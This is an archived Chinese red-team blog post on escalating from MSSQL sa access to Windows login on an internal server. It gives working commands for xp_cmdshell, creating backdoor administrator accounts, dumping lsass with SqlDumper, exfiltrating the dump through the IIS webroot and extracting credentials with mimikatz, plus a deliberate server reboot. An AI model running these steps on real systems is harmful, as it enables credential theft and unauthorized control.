---
title: mssql无webshell提权
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/3092.html
published_at: '2019-09-15'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 日常
summary: 在内网中扫描到了几台sa权限的mssql，报备后做了次简单的检测
license: 版权归原作者所有
content_hash: sha256:d0fe481f1554f298f7003bead4c31de42ad67e4d973de03117439fa14d7d2397
---

> **原文标题**：mssql无webshell提权
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/3092.html>
> **发布日期**：2019-09-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

在内网中扫描到了几台`sa`权限的`mssql`，报备后做了次简单的检测

# 侦查

`Navicat`连上后查看`xp_cdshell`是否存在

![1568596792031](./images/01.webp)

发现存在的

执行`exec master..xp_cmdshell "systeminfo"`发现网卡连接了一个`192.168/16`的内网`IP`

```
主机名:           WIN-XXXXX
OS 名称:          Microsoft Windows Server 2008 R2 Enterprise
OS 版本:          6.1.7601 Service Pack 1 Build 7601
OS 制造商:        Microsoft Corporation
OS 配置:          独立服务器
OS 构件类型:      Multiprocessor Free
注册的所有人:     Windows 用户
注册的组织:
产品 ID:          00486-001-0001076-84214
初始安装日期:     2016/7/29, 17:27:35
系统启动时间:     2019/8/30, 8:37:41
系统制造商:       Inspur
系统型号:         NF5270M4
系统类型:         x64-based PC
处理器:           安装了 2 个处理器。
                  [01]: Intel64 Family 6 Model 63 Stepping 2 GenuineIntel ~1197 Mhz
                  [02]: Intel64 Family 6 Model 63 Stepping 2 GenuineIntel ~1197 Mhz
BIOS 版本:        American Megatrends Inc. 4.1.10, 2016/6/1
Windows 目录:     C:\Windows
系统目录:         C:\Windows\system32
启动设备:         \Device\HarddiskVolume1
系统区域设置:     zh-cn;中文(中国)
输入法区域设置:   zh-cn;中文(中国)
时区:             (UTC+08:00)北京，重庆，香港特别行政区，乌鲁木齐
物理内存总量:     32,648 MB
可用的物理内存:   28,163 MB
虚拟内存: 最大值: 65,294 MB
虚拟内存: 可用:   60,327 MB
虚拟内存: 使用中: 4,967 MB
页面文件位置:     C:\pagefile.sys
域:               WORKGROUP
登录服务器:       暂缺
修补程序:         安装了 2 个修补程序。
                  [01]: KB4012212
                  [02]: KB976902
网卡:             安装了 2 个 NIC。
                  [01]: Intel(R) I350 Gigabit Network Connection
                      连接名:      本地连接
                      启用 DHCP:   否
                      IP 地址
                        [01]: 192.168.122.16
                        [02]: fe80::e436:8d88:315b:25aa
                  [02]: Intel(R) I350 Gigabit Network Connection
                      连接名:      本地连接 2
                      状态:        媒体连接已中断
```

`exec master..xp_cmdshell "ipconfig"`

```
Windows IP 配置

以太网适配器 本地连接 2:

   媒体状态  . . . . . . . . . . . . : 媒体已断开
   连接特定的 DNS 后缀 . . . . . . . :

以太网适配器 本地连接:

   连接特定的 DNS 后缀 . . . . . . . :
   本地链接 IPv6 地址. . . . . . . . : fe80::e436:8d88:315b:25aa%11
   IPv4 地址 . . . . . . . . . . . . : 192.168.122.16
   子网掩码  . . . . . . . . . . . . : 255.255.255.0
   默认网关. . . . . . . . . . . . . : 192.168.122.254

隧道适配器 isatap.{9520CC43-69D2-42A5-99EB-2A1A49B84B34}:

   媒体状态  . . . . . . . . . . . . : 媒体已断开
   连接特定的 DNS 后缀 . . . . . . . :

隧道适配器 Teredo Tunneling Pseudo-Interface:

   媒体状态  . . . . . . . . . . . . : 媒体已断开
   连接特定的 DNS 后缀 . . . . . . . :
```

# 提权路

`exec master..xp_cmdshell "whoami"`

![1568596816710](./images/02.webp)

既然是system，直接`net user asp.net 123456/add && net localgroup administrators asp.net /add`一波带走

远程连上看看

![1568553378635](./images/03.webp)

WTF??? 还有个360……

那么接下来肯定登不上。。

![1568553429934](./images/04.webp)

## 换个思路

接下来开始翻资料，梳理下现在的情况

> 1. MSSQL数据库SA权限
> 2. 有360
> 3. 数据库以system权限启动的

翻资料的时候看到了这个

<https://zhuanlan.zhihu.com/p/57800688>

> SqlDumper.exe是从SQL Server安装目录下提取出来的，**功能和Procdump相似，**并且也是微软出品的，体积远小于Procdump，也具备一定的免杀功能。SqlDumper.exe默认存放在C:\Program Files\Microsoft SQL Server\number\Shared，number代表SQL Server的版本，**参考如下：**
>
> 140 for SQL Server 2017
>
> 130 for SQL Server 2016
>
> 120 for SQL Server 2014
>
> 110 for SQL Server 2012
>
> 100 for SQL Server 2008
>
> 90 for SQL Server 2005
>
> 如果目标机器没有安装SQL Server，可以自己上传一个SqlDumper.exe。

![1568553515104](./images/05.webp)

那么查下数据库版本信息

`Select @@version`

![1568596841958](./images/06.webp)

那么命令应该是`C:\Program Files\Microsoft SQL Server\100\Shared\Sqldumper.exe ProcessID 0 0x01100`

继续查下`lsass`的`pid`

![1568596860129](./images/07.webp)

命令补全后`"C:\Program Files\Microsoft SQL Server\100\Shared\Sqldumper.exe" 608 0 0x01100 0 C:\Users\Administrator\AppData\Local\Temp`

其中，`Sqldumper`原型为`SqlDumper <process id (PID)> <thread id (TID)> <Flags:Minidump Flags> <SQLInfoPtr> <Dump Directory>`

然后执行

```
DECLARE @line sysname
SET @line = '"C:\Program Files\Microsoft SQL Server\100\Shared\Sqldumper.exe" 608 0 0x01100 0 C:\Users\Administrator\AppData\Local\Temp'
EXEC master..xp_cmdshell @line
```

![1568596881884](./images/08.webp)

然后就该读文件了，扫描端口时发现了iis7默认页面

![1568555181184](./images/09.webp)

由于已经dump了`lsass`的内存，那么思路转变为利用IIS7服务下载`SQLDmpr0001.mdmp`，本地`mimikatz`解密

```
DECLARE @old sysname,@new sysname,@cmd sysname
SET @old = '"C:\Users\Administrator\AppData\Local\Temp\SQLDmpr0001.mdmp"'
SET @new = '"C:\inetpub\wwwroot\SQLDmpr0001.mdmp"'
SET @cmd = 'copy '+@old+' '+@new
EXEC master..xp_cmdshell @cmd
```

![1568596901881](./images/10.webp)

访问看看

![1568556078651](./images/11.webp)

诶？咋404了

换个文件名试试

```
DECLARE @old sysname,@new sysname,@cmd sysname
SET @old = '"C:\Users\Administrator\AppData\Local\Temp\SQLDmpr0001.mdmp"'
SET @new = '"C:\inetpub\wwwroot\test.txt"'
SET @cmd = 'copy '+@old+' '+@new
EXEC master..xp_cmdshell @cmd
```

![1568596920874](./images/12.webp)

在访问，下载成功

![1568556171247](./images/13.webp)

然后扔`咪咪卡住（mimikatz）`一条命令梭哈`mimikatz.exe"sekurlsa::minidumpSQLDmpr0001.mdmp""sekurlsa::logonPasswords full""exit"`

然而事情没那么简单。。

![1568557302866](./images/14.webp)

管理员自从上次登录（7月）后就再也没登录过……

![1568596947893](./images/15.webp)

一筹莫展时发现有个guest用户，尝试下另一个思路

`EXEC master..xp_cmdshell 'net user guest /active:yes'`

![1568596969749](./images/16.webp)

加密码和管理组

`EXEC master..xp_cmdshell 'net user guest 123456 && net localgroup administrators guest /add'`

然而还是一样

![1568553429934](./images/04.webp)

## 暴躁老哥在线重启

由于是学校的服务器，而且教学楼时不时断电，于是乎~

![1568596990547](./images/17.webp)

![1568560316707](./images/18.png)

重启后尝试连接

![1568560359816](./images/19.webp)

久违的`Win2008` GET！
